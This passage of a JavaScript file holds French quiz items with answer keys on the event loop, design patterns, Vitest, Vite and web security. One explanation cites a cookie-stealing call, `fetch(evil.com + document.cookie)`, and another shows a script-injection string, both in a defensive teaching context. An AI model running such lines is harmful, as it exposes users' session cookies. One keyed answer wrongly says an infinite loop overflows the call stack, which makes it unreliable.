          "Le registre des fonctions async"
        ],
        correct: 1,
        explication: "Task queue = file FIFO de macrotasks. L'event loop les traite un par un quand la Call Stack est vide et la microtask queue épuisée."
      },
      {
        q: "Que se passe-t-il si on crée une boucle infinie synchrone ?",
        options: [
          "JavaScript passe à la tâche suivante automatiquement",
          "La Call Stack déborde et le navigateur gèle",
          "L'event loop interrompt la boucle après 5 secondes",
          "La boucle s'exécute en background sans bloquer l'UI"
        ],
        correct: 1,
        explication: "Single-threaded : une boucle synchrone infinie bloque TOUT. L'UI gèle, les événements ne sont plus traités, le navigateur devient non-réactif."
      },
      {
        q: "Comment `async/await` se connecte à l'event loop ?",
        options: [
          "`await` crée un nouveau thread",
          "Le code après un `await` devient un callback de microtask (comme `.then()`)",
          "`await` bloque l'event loop",
          "`async` place toute la fonction dans la macrotask queue"
        ],
        correct: 1,
        explication: "`await expr` = sucre syntaxique pour `.then()`. Le code après `await` est mis en microtask queue. La fonction est suspendue mais l'event loop continue."
      },
      {
        q: "Quelle méthode ajoute directement une microtask ?",
        options: [
          "setTimeout(fn, -1)",
          "setImmediate(fn)",
          "queueMicrotask(fn)",
          "Promise.queue(fn)"
        ],
        correct: 2,
        explication: "`queueMicrotask(fn)` ajoute un callback directement dans la microtask queue, comme `Promise.resolve().then(fn)` mais sans créer une Promise."
      },
      {
        q: "Quel est le rôle de l'Event Loop ?",
        options: [
          "Exécuter le code JavaScript ligne par ligne",
          "Surveiller la Call Stack : quand elle est vide, prendre la prochaine tâche en attente",
          "Gérer la mémoire et le garbage collection",
          "Compiler le code JavaScript"
        ],
        correct: 1,
        explication: "L'Event Loop vérifie en permanence si la Call Stack est vide, et si oui, prend la prochaine tâche : microtask queue (prioritaire) ou macrotask queue."
      }
    ]
  },

  '09': {
    titre: 'Patterns & Architecture',
    emoji: '🏛️',
    couleur: '#56d364',
    module: '09-patterns',
    questions: [
      {
        q: "Qu'est-ce que le pattern Observer ?",
        options: [
          "Un objet qui surveille les erreurs",
          "Un système pub/sub : des abonnés sont notifiés quand un sujet change d'état",
          "Un pattern pour observer les performances",
          "Une façon de surveiller les appels réseau"
        ],
        correct: 1,
        explication: "Observer (Pub/Sub) : un émetteur notifie tous ses abonnés quand un événement se produit. Exemple : `store.on('change', callback)`. Découple les composants."
      },
      {
        q: "Qu'est-ce que le pattern Singleton ?",
        options: [
          "Une classe qui ne peut être instanciée qu'une seule fois dans toute l'application",
          "Une classe avec un seul attribut",
          "Une fonction qui ne s'exécute qu'une fois",
          "Un module avec un seul export"
        ],
        correct: 0,
        explication: "Singleton garantit qu'une classe n'a qu'UNE instance. En JS, un module exportant un objet est naturellement un singleton (créé une fois, partagé partout)."
      },
      {
        q: "Qu'est-ce que l'immutabilité ?",
        options: [
          "Ne jamais modifier les variables — utiliser const partout",
          "Ne pas modifier les données existantes mais créer de nouvelles versions — rend le state prévisible",
          "Utiliser Object.freeze() sur tous les objets",
          "Ne jamais réécrire une variable dans une fonction"
        ],
        correct: 1,
        explication: "L'immutabilité = créer de nouveaux objets plutôt que modifier les existants. Rend l'état prévisible, facilite le débogage. `const` ne garantit pas l'immutabilité du contenu."
      },
      {
        q: "Qu'est-ce qu'un `Proxy` JavaScript ?",
        options: [
          "Un serveur intermédiaire pour les requêtes réseau",
          "Un objet qui enveloppe un autre objet et intercepte ses opérations (get, set...)",
          "Un pattern de cache pour les fonctions",
          "Une copie profonde d'un objet"
        ],
        correct: 1,
        explication: "`new Proxy(cible, handler)` intercepte les opérations. Le handler définit des \"traps\" (`get`, `set`, `has`...). Utilisé pour la réactivité dans Vue.js 3."
      },
      {
        q: "Qu'est-ce que le pattern Factory ?",
        options: [
          "Un patron de conception pour créer des usines",
          "Une fonction qui crée et retourne des objets en encapsulant la logique de création",
          "Une classe avec beaucoup de méthodes statiques",
          "Une façon de dupliquer des objets"
        ],
        correct: 1,
        explication: "Une Factory encapsule la création d'objets. Au lieu de `new Animal(type)` avec des conditions, une fonction `creerAnimal(type)` gère la logique et retourne le bon objet."
      },
      {
        q: "Différence entre composition et héritage ?",
        options: [
          "La composition est plus lente",
          "L'héritage (\"est un\") crée des hiérarchies rigides. La composition (\"a un\") assemble des comportements — plus flexible",
          "L'héritage est moderne, la composition est obsolète",
          "Aucune différence pratique"
        ],
        correct: 1,
        explication: "\"Favor composition over inheritance\" : l'héritage profond crée des couplages forts. La composition assemble des comportements indépendants et réutilisables."
      },
      {
        q: "Qu'est-ce que le Module Pattern ?",
        options: [
          "Utiliser `import/export` dans un fichier",
          "Encapsuler du code dans une IIFE ou module ES6 pour créer un scope privé et exposer une API publique",
          "Diviser le code en plusieurs fichiers",
          "Utiliser des classes à la place de fonctions"
        ],
        correct: 1,
        explication: "Le Module Pattern crée un scope privé via IIFE ou modules ES6, expose uniquement l'API publique. Les modules ES6 sont maintenant la solution standard."
      },
      {
        q: "SRP (Single Responsibility Principle) signifie ?",
        options: [
          "Ne pas répéter le code (DRY)",
          "Ne coder que ce dont on a besoin (YAGNI)",
          "Une fonction/classe ne devrait avoir qu'une seule raison de changer",
          "Garder le code simple (KISS)"
        ],
        correct: 2,
        explication: "SRP = une seule responsabilité par unité de code. Facilite les tests, la maintenance et la réutilisation. Premier principe de SOLID."
      },
      {
        q: "Qu'est-ce qu'un EventEmitter ?",
        options: [
          "Un élément HTML qui émet des événements click",
          "Une implémentation de l'Observer : .on(event, cb) pour s'abonner, .emit(event, data) pour déclencher",
          "Le gestionnaire d'événements natif du navigateur",
          "Une façon d'émettre des logs de débogage"
        ],
        correct: 1,
        explication: "EventEmitter expose `.on(event, callback)` et `.emit(event, data)`. C'est la base de Node.js events, similaire à `addEventListener` du DOM."
      },
      {
        q: "Pourquoi utiliser `Object.freeze()` ?",
        options: [
          "Pour améliorer les performances en mémoire",
          "Pour rendre un objet immuable — empêche l'ajout, modification et suppression de propriétés",
          "Pour sérialiser un objet en JSON",
          "Pour créer une copie profonde"
        ],
        correct: 1,
        explication: "`Object.freeze(obj)` rend l'objet superficiellement immuable (les objets imbriqués restent mutables). En mode strict, tenter de modifier lève une TypeError."
      }
    ]
  },

  '10': {
    titre: 'Tests Unitaires',
    emoji: '🧪',
    couleur: '#3fb950',
    module: '10-tests',
    questions: [
      {
        q: "Qu'est-ce qu'un test unitaire ?",
        options: [
          "Un test qui vérifie toute l'application de bout en bout",
          "Un test qui vérifie le comportement d'une unité de code isolée dans différents scénarios",
          "Un test de performance pour mesurer la vitesse",
          "Un test manuel effectué par un développeur"
        ],
        correct: 1,
        explication: "Un test unitaire vérifie UNE unité (fonction, méthode) de façon isolée, avec des données contrôlées. Rapide, déterministe, sans dépendances externes."
      },
      {
        q: "Quelle assertion vérifie qu'une valeur est exactement `5` ?",
        options: [
          "expect(val).equals(5)",
          "expect(val).toBe(5)",
          "assert(val === 5)",
          "check(val).is(5)"
        ],
        correct: 1,
        explication: "`toBe` utilise `===`. Pour les objets/tableaux, utiliser `toEqual` (comparaison profonde). `expect({a:1}).toBe({a:1})` échoue — deux références différentes."
      },
      {
        q: "Différence entre `toBe` et `toEqual` ?",
        options: [
          "Aucune différence",
          "`toBe` compare les références (===). `toEqual` fait une comparaison profonde du contenu",
          "`toEqual` est plus strict que `toBe`",
          "`toBe` pour primitives uniquement, `toEqual` pour tout"
        ],
        correct: 1,
        explication: "`expect({a:1}).toBe({a:1})` ÉCHOUE (deux objets). `expect({a:1}).toEqual({a:1})` PASSE (même contenu). `toBe` pour primitives, `toEqual` pour objets et tableaux."
      },
      {
        q: "À quoi sert `beforeEach` ?",
        options: [
          "Définir les données de test globales du projet",
          "Exécuter du code avant CHAQUE test du bloc describe — pour remettre l'état à zéro",
          "Exécuter du code une seule fois avant tous les tests",
          "Importer les modules nécessaires"
        ],
        correct: 1,
        explication: "`beforeEach` réinitialise l'état avant chaque test, évitant la contamination entre tests. `beforeAll` s'exécute UNE seule fois."
      },
      {
        q: "Qu'est-ce qu'un mock dans les tests ?",
        options: [
          "Un faux test qui passe toujours",
          "Un remplacement contrôlé d'une fonction pour isoler le code testé et vérifier ses appels",
          "Une technique pour tester du code minifié",
          "Un test qui imite le comportement d'un utilisateur"
        ],
        correct: 1,
        explication: "Un mock remplace une dépendance (fetch, console.log...) par une version contrôlée. Permet de vérifier : a-t-il été appelé ? avec quels arguments ? combien de fois ?"
      },
      {
        q: "Comment tester qu'une fonction lève une erreur ?",
        options: [
          "try { maFn(); } catch { assert(true); }",
          "expect(maFn).toThrow()",
          "expect(maFn()).toBe(Error)",
          "assert.throws(maFn)"
        ],
        correct: 1,
        explication: "`expect(maFn).toThrow()` — la fonction est passée SANS `()`. On peut tester le message : `expect(maFn).toThrow('message précis')`."
      },
      {
        q: "Qu'est-ce que le TDD ?",
        options: [
          "Écrire les tests APRÈS avoir fini tout le code",
          "Écrire le test en premier (qui échoue), coder le minimum pour le faire passer, puis refactoriser",
          "Faire tourner les tests uniquement en CI/CD",
          "Tester uniquement les fonctions critiques"
        ],
        correct: 1,
        explication: "TDD = Red → Green → Refactor. 1) Test qui échoue. 2) Code minimum pour le faire passer. 3) Refactoriser. Force une conception testable."
      },
      {
        q: "Comment tester du code async avec Vitest ?",
        options: [
          "Vitest ne supporte pas les tests async",
          "it('nom', async () => { const r = await maFnAsync(); expect(r).toBe(42); })",
          "it('nom', () => { maFnAsync().then(r => expect(r).toBe(42)); })",
          "async it('nom', () => { ... })"
        ],
        correct: 1,
        explication: "Le callback du `it` peut être `async`. Vitest attend la Promise retournée. Sans `async/await` ou `return` de la Promise, le test termine avant la résolution."
      },
      {
        q: "Qu'est-ce que la couverture de code (coverage) ?",
        options: [
          "Le nombre de tests écrits",
          "Le pourcentage de code source exécuté par les tests — lignes, branches, fonctions",
          "La vitesse d'exécution des tests",
          "Le ratio tests/lignes de code"
        ],
        correct: 1,
        explication: "La coverage mesure quelles lignes/branches/fonctions sont exécutées par les tests. 100% n'est pas toujours l'objectif, mais identifier les zones non testées aide à prioriser. `vitest --coverage`."
      },
      {
        q: "Pourquoi organiser les tests avec `describe` ?",
        options: [
          "C'est obligatoire pour que les tests fonctionnent",
          "Pour grouper les tests liés, avoir des messages d'erreur plus clairs et mieux organiser la suite",
          "Pour améliorer les performances",
          "Pour désactiver des tests facilement"
        ],
        correct: 1,
        explication: "`describe` groupe les tests d'une unité. Améliore la lisibilité des rapports, permet des `beforeEach` locaux, facilite la navigation dans les résultats."
      }
    ]
  },

  '11': {
    titre: 'Tooling Moderne',
    emoji: '🛠️',
    couleur: '#f0c419',
    module: '11-tooling',
    questions: [
      {
        q: "Qu'est-ce que Vite et en quoi diffère-t-il de Webpack ?",
        options: [
          "Vite est un framework JS, Webpack est un bundler",
          "Vite sert les ES modules natifs en dev (démarrage instantané). Webpack bundle tout même en dev",
          "Vite est pour React, Webpack pour Vue",
          "Webpack est plus récent que Vite"
        ],
        correct: 1,
        explication: "Vite : pas de bundle en dev (ES modules natifs) → démarrage instantané. En prod, utilise Rollup pour un bundle optimisé. Webpack bundle tout même en dev → plus lent sur les gros projets."
      },
      {
        q: "Qu'est-ce que le Hot Module Replacement (HMR) ?",
        options: [
          "Un système de cache HTTP",
          "Remplacement de modules à la volée sans recharger toute la page — changements instantanés",
          "Une technique d'optimisation de build",
          "Un outil de compression des modules"
        ],
        correct: 1,
        explication: "HMR injecte les changements en temps réel sans rechargement complet. L'état de l'application est préservé. Essentiel pour le développement fluide."
      },
      {
        q: "Qu'est-ce que le Tree Shaking ?",
        options: [
          "Supprimer les fichiers inutilisés du projet",
          "Éliminer automatiquement le code mort (exports non importés) pour réduire la taille du bundle",
          "Réorganiser l'arborescence des fichiers",
          "Minifier le code JavaScript"
        ],
        correct: 1,
        explication: "Tree shaking analyse les imports statiques ES6 et supprime le code jamais importé. `import { filter } from 'lodash-es'` ne bundle que `filter`, pas toute la librairie."
      },
      {
        q: "Que fait ESLint ?",
        options: [
          "Formate le code (indentation, espaces)",
          "Compile TypeScript en JavaScript",
          "Analyse statiquement le code pour détecter erreurs, bugs et non-respects des règles",
          "Minifie le code pour la production"
        ],
        correct: 2,
        explication: "ESLint est un linter : il analyse SANS exécuter. Détecte variables non utilisées, patterns dangereux... Prettier gère le formatage. Les deux sont complémentaires."
      },
      {
        q: "Différence entre ESLint et Prettier ?",
        options: [
          "Ce sont deux outils identiques",
          "ESLint : qualité et bugs du code. Prettier : formatage automatique (indentation, guillemets...)",
          "Prettier analyse, ESLint formate",
          "ESLint pour TypeScript, Prettier pour JavaScript"
        ],
        correct: 1,
        explication: "ESLint = règles de qualité. Prettier = formatage cohérent. On les configure ensemble pour éviter les conflits (plugin `eslint-config-prettier`)."
      },
      {
        q: "Que produit `npm run build` avec Vite ?",
        options: [
          "Un serveur de développement",
          "Des fichiers HTML/CSS/JS optimisés dans `dist/` — minifiés, tree-shakés, avec hashes",
          "Un rapport de couverture de tests",
          "Une documentation automatique"
        ],
        correct: 1,
        explication: "Le build Vite génère dans `dist/` : fichiers minifiés, hachés (cache busting), assets optimisés. Ce dossier est ce qu'on déploie."
      },
      {
        q: "Comment accéder à une variable d'environnement dans Vite ?",
        options: [
          "process.env.MA_VARIABLE",
          "Vite ne supporte pas les variables d'env",
          "import.meta.env.VITE_MA_VARIABLE (doit commencer par VITE_)",
          "window.env.MA_VARIABLE"
        ],
        correct: 2,
        explication: "Vite expose via `import.meta.env` les variables préfixées `VITE_`. Les autres ne sont pas exposées au client par sécurité."
      },
      {
        q: "Qu'est-ce que le Code Splitting ?",
        options: [
          "Diviser un fichier manuellement",
          "Diviser automatiquement le bundle en chunks chargés à la demande — améliore le chargement initial",
          "Séparer CSS et JavaScript",
          "Diviser le code entre développeurs"
        ],
        correct: 1,
        explication: "Code splitting charge uniquement le code nécessaire au départ. Les routes/fonctionnalités tardives sont dans des chunks séparés. `import()` dynamique l'active."
      },
      {
        q: "Que signifie `\"type\": \"module\"` dans package.json ?",
        options: [
          "Le projet utilise TypeScript",
          "Tous les .js sont traités comme ES modules (import/export) et non CommonJS (require)",
          "Le projet est privé",
          "Vite est utilisé comme bundler"
        ],
        correct: 1,
        explication: "Par défaut, Node.js traite les `.js` comme CommonJS. `\"type\": \"module\"` active les ES modules natifs pour tous les `.js`."
      },
      {
        q: "Pourquoi les fichiers de build ont-ils des hashes dans leur nom ? (ex: main.a3f9c.js)",
        options: [
          "Pour obscurcir le code",
          "Pour le cache busting : le hash change si le contenu change, forçant le navigateur à télécharger la nouvelle version",
          "Pour des raisons de sécurité",
          "Pour permettre plusieurs versions simultanées"
        ],
        correct: 1,
        explication: "Le hash est un fingerprint du contenu. Si le code ne change pas, le hash reste identique → le navigateur utilise son cache. Si ça change, le hash change → téléchargement automatique."
      }
    ]
  },

  'final': {
    titre: 'QCM Final — Tous les modules',
    emoji: '🏆',
    couleur: '#d2a8ff',
    module: null,
    questions: [
      {
        q: "Ordre d'exécution :\nsetTimeout(fn1, 0);\nPromise.resolve().then(fn2);\nfn3();",
        options: ["fn1, fn2, fn3", "fn3, fn1, fn2", "fn3, fn2, fn1", "fn2, fn3, fn1"],
        correct: 2,
        explication: "Synchrone (fn3) → microtasks (fn2 — Promise) → macrotasks (fn1 — setTimeout). Règle d'or : sync → microtasks → macrotasks."
      },
      {
        q: "Que retourne `[1, [2, [3]]].flat(Infinity)` ?",
        options: ["[1, 2, 3]", "[1, [2, 3]]", "[1, 2, [3]]", "Erreur"],
        correct: 0,
        explication: "`flat(Infinity)` aplatit à toutes les profondeurs. `flat()` sans argument aplatit d'un seul niveau."
      },
      {
        q: "Que produit la coercition de type dans `1 + '2'` ?",
        options: [
          "Erreur — types incompatibles",
          "JS convertit automatiquement : '12' (chaîne)",
          "3 (JS additionne les valeurs numériques)",
          "NaN"
        ],
        correct: 1,
        explication: "`+` avec une string = concaténation. `1 + '2' = '12'`. C'est pourquoi `===` est préférable à `==` et pourquoi on convertit explicitement avec `Number()`."
      },
      {
        q: "Comment créer une Promise qui rejette immédiatement ?",
        options: [
          "new Promise(() => throw new Error())",
          "Promise.reject(new Error('message'))",
          "new Promise(reject => reject())",
          "Promise.fail(new Error())"
        ],
        correct: 1,
        explication: "`Promise.reject(raison)` crée une Promise déjà rejetée. Toujours traiter avec `.catch()` pour éviter les unhandled rejections."
      },
      {
        q: "Que signifie l'encapsulation dans la POO ?",
        options: [
          "Hériter des méthodes d'une classe parente",
          "Regrouper données et méthodes liées, en masquant les détails d'implémentation",
          "Créer plusieurs instances d'une même classe",
          "Surcharger les méthodes d'une classe parente"
        ],
        correct: 1,
        explication: "L'encapsulation regroupe données et comportements dans une classe, exposant uniquement ce qui est nécessaire via une interface publique. Les `#` privés en JS en sont une implémentation."
      },
      {
        q: "Pourquoi `htmlEscape()` est-il essentiel avant d'injecter dans `innerHTML` ?",
        options: [
          "Pour améliorer les performances",
          "Pour formater le texte",
          "Pour prévenir les XSS : transformer `<script>` en `&lt;script&gt;` — texte inoffensif affiché, jamais exécuté",
          "Pour compresser le HTML"
        ],
        correct: 2,
        explication: "Sans escaping, un utilisateur peut injecter `<script>alert('XSS')</script>`. Avec htmlEscape, `<` devient `&lt;` — le navigateur l'affiche comme texte, ne l'exécute pas."
      },
      {
        q: "Avantage de `Promise.allSettled` sur `Promise.all` ?",
        options: [
          "`allSettled` est plus rapide",
          "`allSettled` attend toutes les promises quelle que soit leur issue — `all` échoue dès la première rejection",
          "`allSettled` ne retourne que les succès",
          "`all` supporte plus de promises"
        ],
        correct: 1,
        explication: "Quand on veut traiter chaque résultat indépendamment (ex: 10 appels API où certains peuvent échouer), `allSettled` retourne `[{status:'fulfilled',value}|{status:'rejected',reason}]`."
      },
      {
        q: "Complexité de `Array.find()` dans le pire cas ?",
        options: ["O(1)", "O(log n)", "O(n)", "O(n²)"],
        correct: 2,
        explication: "`find()` parcourt linéairement jusqu'à trouver l'élément ou atteindre la fin. Pire cas (absent ou dernier) : O(n)."
      },
      {
        q: "Qu'est-ce que le tree shaking dans le bundling ?",
        options: [
          "Supprimer les fichiers inutilisés du disque",
          "Éliminer le code jamais importé pour réduire la taille du bundle",
          "Réorganiser les modules",
          "Compresser les images"
        ],
        correct: 1,
        explication: "Grâce aux imports statiques ES6, le bundler sait exactement quels exports sont utilisés. Le code non-importé est supprimé. Nécessite des modules ES6 (pas CommonJS)."
      },
      {
        q: "Quelle assertion Vitest vérifie qu'un tableau contient un élément ?",
        options: [
          "expect(arr).includes(item)",
          "expect(arr).toContain(item)",
          "expect(arr).hasItem(item)",
          "expect(arr).contains(item)"
        ],
        correct: 1,
        explication: "`toContain` vérifie la présence (par `===`). Pour les objets : `toContainEqual` (comparaison profonde). `toHaveLength` vérifie la taille."
      },
      {
        q: "Délégation d'événements sur une liste dynamique ?",
        options: [
          "Ré-attacher les listeners à chaque mise à jour du DOM",
          "Listener sur le parent, filtrer avec `event.target` — fonctionne même pour les éléments ajoutés après",
          "Utiliser MutationObserver pour détecter les nouveaux éléments",
          "Impossible d'écouter les événements sur des éléments dynamiques"
        ],
        correct: 1,
        explication: "Les événements remontent (bubble). Un listener sur le parent capte les événements de TOUS ses enfants, même futurs. `event.target` identifie l'élément cliqué."
      },
      {
        q: "Différence entre `null` et `undefined` ?",
        options: [
          "Ce sont des synonymes",
          "`undefined` = variable non initialisée. `null` = absence de valeur intentionnelle",
          "`null` est un objet, `undefined` est un type primitif",
          "Les deux réponses B et C sont correctes"
        ],
        correct: 3,
        explication: "`undefined` : valeur par défaut si non initialisée. `null` : absence intentionnelle. ET `typeof null === 'object'` (bug historique), `typeof undefined === 'undefined'`."
      },
      {
        q: "Qu'est-ce qu'un générateur JavaScript (`function*`) ?",
        options: [
          "Une fonction qui génère du code automatiquement",
          "Une fonction pausable et reprisable — retourne un itérateur, produit des valeurs avec `yield`",
          "Une fonction qui s'exécute en parallèle",
          "Une fonction qui génère des nombres aléatoires"
        ],
        correct: 1,
        explication: "Un générateur peut être pausé avec `yield` et repris avec `.next()`. Utile pour les séquences paresseuses, la pagination async, les flux de données infinis."
      },
      {
        q: "Comment une closure crée-t-elle un état privé ?",
        options: [
          "En utilisant `private`",
          "La variable externe n'est accessible qu'à la fonction interne — inaccessible depuis l'extérieur",
          "En déclarant les variables avec `const`",
          "En utilisant des WeakMap"
        ],
        correct: 1,
        explication: "Ex: `function compteur() { let n = 0; return () => ++n; }`. `n` est privée — seule la fonction retournée peut la modifier. Pattern d'encapsulation avant les classes."
      },
      {
        q: "Pourquoi ne pas mettre `node_modules/` dans git ?",
        options: [
          "Git ne supporte pas les dossiers volumineux",
          "Peut peser des centaines de Mo — recréable avec `npm install` depuis package.json + lock file",
          "Pour des raisons de licence",
          "node_modules est automatiquement ignoré"
        ],
        correct: 1,
        explication: "`package.json` + `package-lock.json` suffisent pour recréer l'environnement. `node_modules/` = des milliers de fichiers à ne jamais commiter."
      },
      {
        q: "Valeur de `this` dans une méthode d'objet appelée normalement ?",
        options: [
          "window / global",
          "undefined",
          "L'objet sur lequel la méthode est appelée",
          "La classe dont l'objet est une instance"
        ],
        correct: 2,
        explication: "`monObj.maMethode()` → `this === monObj`. Mais `const fn = monObj.maMethode; fn()` → `this` = undefined (strict mode) ou window. Contexte d'appel, pas de définition."
      },
      {
        q: "Comment garantir que 3 fetch s'exécutent en séquence ?",
        options: [
          "fetch(u1).then(() => fetch(u2)).then(() => fetch(u3))",
          "Promise.all([fetch(u1), fetch(u2), fetch(u3)])",
          "async function f() { await fetch(u1); await fetch(u2); await fetch(u3); }",
          "Les options A et C sont correctes"
        ],
        correct: 3,
        explication: "Séquence = attendre que chaque requête finisse avant la suivante. `.then()` chaîné OU `await` en séquence fonctionnent. `Promise.all` est PARALLÈLE."
      },
      {
        q: "Que fait `Object.keys(obj).length === 0` ?",
        options: [
          "Vérifie si l'objet est null",
          "Vérifie si l'objet est vide (sans propriétés propres énumérables)",
          "Vérifie si l'objet a 0 comme valeur",
          "Erreur — length n'existe pas sur les arrays de keys"
        ],
        correct: 1,
        explication: "`Object.keys()` retourne un tableau des propriétés propres énumérables. Si longueur = 0, l'objet est vide."
      },
      {
        q: "Qu'est-ce qu'une Content Security Policy (CSP) ?",
        options: [
          "Un chiffrement du contenu de la page",
          "Un header/meta qui contrôle les sources autorisées (scripts, styles, images) — bloque les ressources non approuvées",
          "Un système d'authentification",
          "Un filtre de contenu"
        ],
        correct: 1,
        explication: "CSP défend contre les XSS : indique au navigateur quelles origines sont autorisées. `script-src 'self'` bloque les scripts injectés par XSS provenant d'autres origines."
      },
      {
        q: "Pourquoi remplacer `eval()` par un parser custom dans une calculatrice ?",
        options: [
          "eval() est trop lent",
          "eval() exécute du JS arbitraire — un attaquant peut exécuter `fetch(evil.com + document.cookie)`",
          "eval() ne supporte pas les maths",
          "Les navigateurs modernes ont désactivé eval()"
        ],
        correct: 1,
        explication: "`eval()` exécute n'importe quelle chaîne comme du code JS. Un parser custom n'accepte que `[0-9+\\-*/.()]` — zéro risque d'injection de code."
      }
    ]
  }
};
